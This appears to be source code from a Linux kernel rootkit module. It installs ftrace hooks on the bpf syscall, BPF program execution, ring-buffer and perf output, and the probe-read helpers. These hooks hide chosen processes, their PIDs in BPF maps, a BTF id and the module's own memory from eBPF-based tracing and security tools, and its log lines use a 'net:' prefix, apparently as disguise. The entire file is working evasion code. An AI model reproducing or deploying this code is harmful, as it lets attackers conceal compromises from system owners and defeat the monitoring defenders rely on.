DEFINE_BPF_TRACE_HOOK(9,  (void *l, u64 a1, u64 a2, u64 a3, u64 a4, u64 a5, u64 a6, u64 a7, u64 a8, u64 a9), (l, a1, a2, a3, a4, a5, a6, a7, a8, a9))
DEFINE_BPF_TRACE_HOOK(10, (void *l, u64 a1, u64 a2, u64 a3, u64 a4, u64 a5, u64 a6, u64 a7, u64 a8, u64 a9, u64 a10), (l, a1, a2, a3, a4, a5, a6, a7, a8, a9, a10))
DEFINE_BPF_TRACE_HOOK(11, (void *l, u64 a1, u64 a2, u64 a3, u64 a4, u64 a5, u64 a6, u64 a7, u64 a8, u64 a9, u64 a10, u64 a11), (l, a1, a2, a3, a4, a5, a6, a7, a8, a9, a10, a11))
DEFINE_BPF_TRACE_HOOK(12, (void *l, u64 a1, u64 a2, u64 a3, u64 a4, u64 a5, u64 a6, u64 a7, u64 a8, u64 a9, u64 a10, u64 a11, u64 a12), (l, a1, a2, a3, a4, a5, a6, a7, a8, a9, a10, a11, a12))

typedef u32 (*t_bpf_prog_run_fn)(u64 *regs, const struct bpf_insn *insn);
static t_bpf_prog_run_fn orig_bpf_prog_run_fn = NULL;

static notrace u32 hook_bpf_prog_run_fn(u64 *regs, const struct bpf_insn *insn)
{
    if (!orig_bpf_prog_run_fn) return 0;
    if (!in_nmi()) {
        if (is_child_of_hidden_process((int)READ_ONCE(current->tgid)) ||
            is_child_of_hidden_process((int)READ_ONCE(current->pid)))
            return 0;
    }
    return orig_bpf_prog_run_fn(regs, insn);
}

static asmlinkage long (*orig_bpf)(const struct pt_regs *);
static asmlinkage long (*orig_bpf_ia32)(const struct pt_regs *);

/* Resolved in bpf_hook_init(); comparing f_op avoids trusting private_data
 * from an arbitrary file descriptor passed to bpf(). */
static const struct file_operations *bpf_map_fops_p;

static notrace bool nch_bpf_map_from_fd(u32 map_fd, struct bpf_map **map_out,
                                        struct fd *fd_out)
{
    struct file *file;

    *fd_out = fdget(map_fd);
    file = NCH_FD_FILE(*fd_out);
    if (!file || !bpf_map_fops_p || file->f_op != bpf_map_fops_p) {
        fdput(*fd_out);
        return false;
    }
    *map_out = file->private_data;
    if (!*map_out) {
        fdput(*fd_out);
        return false;
    }
    return true;
}

static notrace u32 nch_bpf_map_key_size(u32 map_fd)
{
    struct bpf_map *map = NULL;
    struct fd mf;
    u32 ks = 0;

    if (nch_bpf_map_from_fd(map_fd, &map, &mf)) {
        if (map && map->key_size >= sizeof(u32))
            ks = map->key_size;
        fdput(mf);
    }
    return ks;
}

#if LINUX_VERSION_CODE >= KERNEL_VERSION(5,6,0)

/* Copy one batch entry leftwards in user memory without a large allocation.
 * Use get_user/put_user byte transfers: they do not run hardened-usercopy
 * stack-frame checks on a local scratch buffer (Ubuntu 5.15 FRAME_POINTER=y
 * aborts copy_from_user to a module stack object called through a kprobe/
 * ftrace hook with BAD_STACK). Safe for overlapping dst < src. */
static notrace int nch_user_move(u64 dst, u64 src, size_t len)
{
    while (len) {
        u8 v;

        if (get_user(v, (u8 __user *)(unsigned long)src))
            return -EFAULT;
        if (put_user(v, (u8 __user *)(unsigned long)dst))
            return -EFAULT;
        src++;
        dst++;
        len--;
    }
    return 0;
}

static notrace void nch_zero_user(u64 ptr, size_t len)
{
    while (ptr && len) {
        if (put_user((u8)0, (u8 __user *)(unsigned long)ptr))
            return;
        ptr++;
        len--;
    }
}

static notrace int nch_bpf_batch_compact(u64 keys, u64 values, u32 count,
                                          u32 key_size, u32 value_size,
                                          bool has_values, u32 *out_count)
{
    u32 i, w = 0;

    if (!keys || !key_size || count > (1U << 20))
        return -EINVAL;
    if (has_values && (!values || !value_size))
        return -EINVAL;
    for (i = 0; i < count; i++) {
        u64 kp = keys + (u64)i * key_size;

        if (key_size >= sizeof(u32) && nch_bpf_ukey_hidden(kp, key_size))
            continue;
        if (w != i) {
            if (nch_user_move(keys + (u64)w * key_size, kp, key_size))
                return -EFAULT;
            if (has_values &&
                nch_user_move(values + (u64)w * value_size,
                              values + (u64)i * value_size, value_size))
                return -EFAULT;
        }
        w++;
    }
    *out_count = w;
    return 0;
}

static notrace long nch_bpf_batch_dispatch(const struct pt_regs *regs,
                                           int cmd,
                                           union bpf_attr __user *uattr,
                                           asmlinkage long (*orig_fn)(const struct pt_regs *))
{
    struct bpf_map *map = NULL;
    struct fd mf;
    u32 map_fd = 0, count = 0, ks = 0, vs = 0, w = 0;
    u64 keys = 0, values = 0;
    bool has_values, prefilter;
    long rc;

    if (get_user(map_fd, &uattr->batch.map_fd))
        return orig_fn(regs);
    if (!nch_bpf_map_from_fd(map_fd, &map, &mf))
        return orig_fn(regs);
    ks = map->key_size;
    vs = map->value_size;
    if (get_user(count, &uattr->batch.count) ||
        get_user(keys, &uattr->batch.keys) ||
        get_user(values, &uattr->batch.values)) {
        fdput(mf);
        return orig_fn(regs);
    }

    has_values = (cmd == BPF_MAP_LOOKUP_BATCH ||
                  cmd == BPF_MAP_LOOKUP_AND_DELETE_BATCH ||
                  cmd == BPF_MAP_UPDATE_BATCH);
    prefilter = (cmd == BPF_MAP_UPDATE_BATCH ||
                 cmd == BPF_MAP_DELETE_BATCH);

    if (!prefilter) {
        int crc;

        fdput(mf);
        rc = orig_fn(regs);
        /* Batch lookup returns -ENOENT after filling the last entries when
         * the map is exhausted; those entries still need filtering. */
        if (rc != 0 && rc != -ENOENT)
            return rc;
        if (get_user(count, &uattr->batch.count) ||
            get_user(keys, &uattr->batch.keys) ||
            get_user(values, &uattr->batch.values))
            return rc;
        crc = nch_bpf_batch_compact(keys, values, count, ks, vs,
                                    has_values, &w);
        if (crc == 0) {
            if (w != count) {
                put_user(w, &uattr->batch.count);
                /* Do not leave the hidden entries in the caller's tail
                 * slots after compacting the visible ones down. */
                nch_zero_user(keys + (u64)w * ks,
                              (size_t)(count - w) * ks);
                if (has_values)
                    nch_zero_user(values + (u64)w * vs,
                                  (size_t)(count - w) * vs);
            }
        } else {
            /* A successful lookup already copied every entry to user
             * memory; fail closed by hiding the whole returned batch. */
            put_user(0, &uattr->batch.count);
            nch_zero_user(keys, (size_t)count * ks);
            if (has_values)
                nch_zero_user(values, (size_t)count * vs);
        }
        return rc;
    }

    rc = nch_bpf_batch_compact(keys, values, count, ks, vs,
                               has_values, &w);
    fdput(mf);
    if (rc)
        return rc;
    if (w != count && put_user(w, &uattr->batch.count))
        return -EFAULT;
    return orig_fn(regs);
}
#endif /* >= 5.6 */

/* Shared raw-bpf syscall filter for x64 (cmd=di, attr=si) and ia32
 * (cmd=bx, attr=cx). Reads the first 4 bytes of the map key directly from
 * the user attribute so a hidden PID key cannot be stashed even when the
 * map key is u64 (low 32 bits on little-endian) and filters BTF idr walks. */
static notrace long bpf_syscall_dispatch(const struct pt_regs *regs,
                                         int cmd,
                                         union bpf_attr __user *uattr,
                                         asmlinkage long (*orig_fn)(const struct pt_regs *))
{
    u32 id, hidden;
    long rc;

    if (!orig_fn) return -ENOSYS;

    if ((cmd == BPF_MAP_LOOKUP_ELEM || cmd == BPF_MAP_UPDATE_ELEM ||
         cmd == BPF_MAP_DELETE_ELEM ||
         cmd == BPF_MAP_LOOKUP_AND_DELETE_ELEM) && uattr) {
        u64 key_ptr = 0;
        u32 map_fd = 0, ks = sizeof(u32);
        bool lookup = (cmd == BPF_MAP_LOOKUP_ELEM ||
                       cmd == BPF_MAP_LOOKUP_AND_DELETE_ELEM);

        if (!get_user(map_fd, &uattr->map_fd)) {
            u32 mks = nch_bpf_map_key_size(map_fd);

            if (mks)
                ks = mks;
        }
        if (!get_user(key_ptr, &uattr->key) &&
            nch_bpf_ukey_hidden(key_ptr, ks))
            return lookup ? -ENOENT : 0;
    }

    if (cmd == BPF_MAP_GET_NEXT_KEY && uattr) {
        u64 orig_key = 0, next_key = 0;
        u32 map_fd = 0, ks = sizeof(u32);
        int iter;
        bool skipped_hidden = false;

        if (!get_user(map_fd, &uattr->map_fd)) {
            u32 mks = nch_bpf_map_key_size(map_fd);

            if (mks)
                ks = mks;
        }
        if (get_user(orig_key, &uattr->key))
            return orig_fn(regs);
        for (iter = 0; iter < 4096; iter++) {
            rc = orig_fn(regs);
            if (rc != 0)
                break;
            if (get_user(next_key, &uattr->next_key) || !next_key)
                break;
            if (!nch_bpf_ukey_hidden(next_key, ks))
                break;
            skipped_hidden = true;
            /* Hidden next key: continue the walk from it, but point the
             * input key at the caller's next_key buffer so the original
             * input buffer is never modified. */
            if (put_user(next_key, &uattr->key)) {
                rc = -ENOENT;
                break;
            }
        }
        if (iter == 4096)
            rc = -ENOENT;
        if (skipped_hidden && rc != 0 && next_key)
            put_user(0U, (u32 __user *)(unsigned long)next_key);
        put_user(orig_key, &uattr->key);
        return rc;
    }

#if LINUX_VERSION_CODE >= KERNEL_VERSION(5,6,0)
    if (uattr && (cmd == BPF_MAP_LOOKUP_BATCH ||
                  cmd == BPF_MAP_LOOKUP_AND_DELETE_BATCH ||
                  cmd == BPF_MAP_UPDATE_BATCH ||
                  cmd == BPF_MAP_DELETE_BATCH))
        return nch_bpf_batch_dispatch(regs, cmd, uattr, orig_fn);
#endif

    hidden = READ_ONCE(nch_hidden_btf_id);
    if (hidden) {
        if (cmd == BPF_BTF_GET_FD_BY_ID && uattr) {
            if (!get_user(id, &uattr->btf_id) && id == hidden)
                return -ENOENT;
        }
        if (cmd == BPF_BTF_GET_NEXT_ID && uattr) {
            rc = orig_fn(regs);
            if (rc == 0 && !get_user(id, &uattr->next_id) &&
                id == hidden) {
                if (!put_user(id, &uattr->start_id))
                    rc = orig_fn(regs);
            }
            return rc;
        }
    }

    return orig_fn(regs);
}

static notrace asmlinkage long hook_bpf(const struct pt_regs *regs)
{
    return bpf_syscall_dispatch(regs, (int)regs->di,
                                (union bpf_attr __user *)(unsigned long)regs->si,
                                orig_bpf);
}

static notrace asmlinkage long hook_bpf_ia32(const struct pt_regs *regs)
{
    return bpf_syscall_dispatch(regs, (int)regs->bx,
                                (union bpf_attr __user *)(unsigned long)regs->cx,
                                orig_bpf_ia32);
}

/* BPF probe-read helper redaction.  The iterator/ringbuf/perf hooks above
 * filter *events*; a tracing program can instead read kernel memory directly
 * through the probe-read helpers and exfiltrate it via a map.  Redact reads
 * that touch our module sections or a hidden task_struct.  This covers the
 * helper path only: direct BTF pointer loads (bpf_get_current_task_btf() or
 * typed fentry arguments) do not call these helpers and are intentionally
 * out of scope here. */
typedef u64 (*nch_bpf_probe_read_fn)(void *dst, u32 size,
                                     const void *unsafe_ptr);

static notrace u64 nch_bpf_probe_read_common(void *dst, u32 size,
                                             const void *unsafe_ptr,
                                             nch_bpf_probe_read_fn orig)
{
    if (!orig)
        return (u64)-ENOSYS;
    if (size && unsafe_ptr && sd_hidden_range(unsafe_ptr, size)) {
        if (dst)
            memset(dst, 0, size);
        return (u64)-EFAULT;
    }
    return orig(dst, size, unsafe_ptr);
}

#if LINUX_VERSION_CODE >= KERNEL_VERSION(5,5,0)
static nch_bpf_probe_read_fn orig_bpf_probe_read_kernel;
static nch_bpf_probe_read_fn orig_bpf_probe_read_kernel_str;

static notrace u64 hook_bpf_probe_read_kernel(void *dst, u32 size,
                                              const void *unsafe_ptr)
{
    return nch_bpf_probe_read_common(dst, size, unsafe_ptr,
                                     orig_bpf_probe_read_kernel);
}

static notrace u64 hook_bpf_probe_read_kernel_str(void *dst, u32 size,
                                                  const void *unsafe_ptr)
{
    return nch_bpf_probe_read_common(dst, size, unsafe_ptr,
                                     orig_bpf_probe_read_kernel_str);
}

#ifdef CONFIG_ARCH_HAS_NON_OVERLAPPING_ADDRESS_SPACE
static nch_bpf_probe_read_fn orig_bpf_probe_read_compat;
static nch_bpf_probe_read_fn orig_bpf_probe_read_compat_str;

static notrace u64 hook_bpf_probe_read_compat(void *dst, u32 size,
                                              const void *unsafe_ptr)
{
    return nch_bpf_probe_read_common(dst, size, unsafe_ptr,
                                     orig_bpf_probe_read_compat);
}

static notrace u64 hook_bpf_probe_read_compat_str(void *dst, u32 size,
                                                  const void *unsafe_ptr)
{
    return nch_bpf_probe_read_common(dst, size, unsafe_ptr,
                                     orig_bpf_probe_read_compat_str);
}
#endif /* CONFIG_ARCH_HAS_NON_OVERLAPPING_ADDRESS_SPACE */
#else /* < 5.5: bpf_probe_read/_str are the kernel-read helpers */
static nch_bpf_probe_read_fn orig_bpf_probe_read;
static nch_bpf_probe_read_fn orig_bpf_probe_read_str;

static notrace u64 hook_bpf_probe_read(void *dst, u32 size,
                                       const void *unsafe_ptr)
{
    return nch_bpf_probe_read_common(dst, size, unsafe_ptr,
                                     orig_bpf_probe_read);
}

static notrace u64 hook_bpf_probe_read_str(void *dst, u32 size,
                                           const void *unsafe_ptr)
{
    return nch_bpf_probe_read_common(dst, size, unsafe_ptr,
                                     orig_bpf_probe_read_str);
}
#endif


#else
/* F8 (P6): bpf/perf internals are modern-kernel shaped
 * (frag union 4.14+, perf_trace_run_bpf_submit 4.9+) — hook bodies
 * are ftrace-style and the table is gated empty on <4.17 anyway.
 * Known-limit: no BPF-event hiding on the kprobe backend. */
#endif

#if LINUX_VERSION_CODE >= KERNEL_VERSION(4,17,0)
static struct ftrace_hook hooks[] = {
    HOOK("bpf_map_lookup_elem",       hook_bpf_map_lookup_elem,       &orig_bpf_map_lookup_elem),
    HOOK("bpf_map_update_elem",       hook_bpf_map_update_elem,       &orig_bpf_map_update_elem),
    HOOK("array_map_update_elem",     hook_array_map_update_elem,     &orig_array_map_update_elem),
    HOOK("bpf_ringbuf_output",           hook_bpf_ringbuf_output,           &orig_bpf_ringbuf_output),
    HOOK("bpf_ringbuf_reserve",          hook_bpf_ringbuf_reserve,          &orig_bpf_ringbuf_reserve),
    HOOK("bpf_ringbuf_submit",           hook_bpf_ringbuf_submit,           &orig_bpf_ringbuf_submit),
    HOOK("bpf_ringbuf_reserve_dynptr",   hook_bpf_ringbuf_reserve_dynptr,   &orig_bpf_ringbuf_reserve_dynptr),
    HOOK("bpf_ringbuf_submit_dynptr",    hook_bpf_ringbuf_submit_dynptr,    &orig_bpf_ringbuf_submit_dynptr),
    HOOK("perf_event_output",         hook_perf_event_output,         &orig_perf_event_output),
    HOOK("perf_trace_run_bpf_submit", hook_perf_trace_run_bpf_submit, &orig_perf_trace_run_bpf_submit),
    HOOK("bpf_iter_run_prog",         hook_bpf_iter_run_prog,         &orig_bpf_iter_run_prog),
    HOOK("bpf_seq_write",             hook_bpf_seq_write,             &orig_bpf_seq_write),
    HOOK("bpf_seq_printf",            hook_bpf_seq_printf,            &orig_bpf_seq_printf),
    HOOK("__x64_sys_bpf",             hook_bpf,                       &orig_bpf),
    HOOK("__ia32_sys_bpf",            hook_bpf_ia32,                  &orig_bpf_ia32),
    HOOK("trace_call_bpf",            hook_trace_call_bpf,            &orig_trace_call_bpf),
    HOOK("bpf_trace_run1",            hook_bpf_trace_run1,            &orig_bpf_trace_run1),
    HOOK("bpf_trace_run2",            hook_bpf_trace_run2,            &orig_bpf_trace_run2),
    HOOK("bpf_trace_run3",            hook_bpf_trace_run3,            &orig_bpf_trace_run3),
    HOOK("bpf_trace_run4",            hook_bpf_trace_run4,            &orig_bpf_trace_run4),
    HOOK("bpf_trace_run5",            hook_bpf_trace_run5,            &orig_bpf_trace_run5),
    HOOK("bpf_trace_run6",            hook_bpf_trace_run6,            &orig_bpf_trace_run6),
    HOOK("bpf_trace_run7",            hook_bpf_trace_run7,            &orig_bpf_trace_run7),
    HOOK("bpf_trace_run8",            hook_bpf_trace_run8,            &orig_bpf_trace_run8),
    HOOK("bpf_trace_run9",            hook_bpf_trace_run9,            &orig_bpf_trace_run9),
    HOOK("bpf_trace_run10",           hook_bpf_trace_run10,           &orig_bpf_trace_run10),
    HOOK("bpf_trace_run11",           hook_bpf_trace_run11,           &orig_bpf_trace_run11),
    HOOK("bpf_trace_run12",           hook_bpf_trace_run12,           &orig_bpf_trace_run12),
    HOOK("___bpf_prog_run",           hook_bpf_prog_run_fn,           &orig_bpf_prog_run_fn),
#if LINUX_VERSION_CODE >= KERNEL_VERSION(5,5,0)
    HOOK("bpf_probe_read_kernel",     hook_bpf_probe_read_kernel,     &orig_bpf_probe_read_kernel),
    HOOK("bpf_probe_read_kernel_str", hook_bpf_probe_read_kernel_str, &orig_bpf_probe_read_kernel_str),
#ifdef CONFIG_ARCH_HAS_NON_OVERLAPPING_ADDRESS_SPACE
    HOOK("bpf_probe_read_compat",     hook_bpf_probe_read_compat,     &orig_bpf_probe_read_compat),
    HOOK("bpf_probe_read_compat_str", hook_bpf_probe_read_compat_str, &orig_bpf_probe_read_compat_str),
#endif
#else
    HOOK("bpf_probe_read",            hook_bpf_probe_read,            &orig_bpf_probe_read),
    HOOK("bpf_probe_read_str",        hook_bpf_probe_read_str,        &orig_bpf_probe_read_str),
#endif
};
#else
/* <4.17: bodies are ftrace-style — registered but inert would crash
 * (NULL RIP, serial-verified). Gated empty until per-hook conversion
 * (P6). See docs/KPROBE_BACKEND.md. */
static struct ftrace_hook hooks[0];
#endif

notrace int bpf_hook_init(void)
{
    int ret, installed = 0, i;

#if LINUX_VERSION_CODE < KERNEL_VERSION(4,17,0)
    /* F8 known-limit: no BPF-event hiding on the kprobe backend —
     * table empty, helpers gated out. Nothing to install. */
    return 0;
#else
    init_hidden_ip();
    atomic64_set(&ebpf_obf_key, 0);

    fn_map_next   = (t_map_next)  resolve_sym("bpf_map_get_curr_or_next");
    fn_map_put    = (t_map_put)   resolve_sym("bpf_map_put");
    fn_rb_discard        = (t_rb_discard)        resolve_sym("bpf_ringbuf_discard");
    fn_rb_discard_dynptr = (t_rb_discard_dynptr) resolve_sym("bpf_ringbuf_discard_dynptr");
    bpf_map_fops_p = (const struct file_operations *)resolve_sym("bpf_map_fops");
#if LINUX_VERSION_CODE >= KERNEL_VERSION(5,6,0)
    if (!bpf_map_fops_p)
        pr_err("net: bpf_map_fops unresolved; batch map filtering unavailable\n");
#endif

    find_config_map_va();
#endif

    for (i = 0; i < ARRAY_SIZE(hooks); i++) {
        ret = fh_install_hook(&hooks[i]);
        if (ret == 0) {
            installed++;
        } else {
            /* Same diagnosis aid as fh_install_hooks_optional: a skipped
             * row is a fail-open feature with no other trace (pr_debug
             * never reaches dmesg). C29 on Debian 12 6.1 / Ubuntu 22.04
             * 5.15 looked exactly like this — hook armed per kallsyms but
             * the syscall filter never fired, with nothing in the log. */
            hooks[i].address = 0;
            hooks[i].installed = false;
            pr_err("net: bpf hook %s skipped (err %d)\n", hooks[i].name, ret);
        }
    }

    if (installed == 0) return -ENOENT;
    return 0;
}

notrace void bpf_hook_exit(void)
{
    fh_remove_hooks(hooks, ARRAY_SIZE(hooks));
}
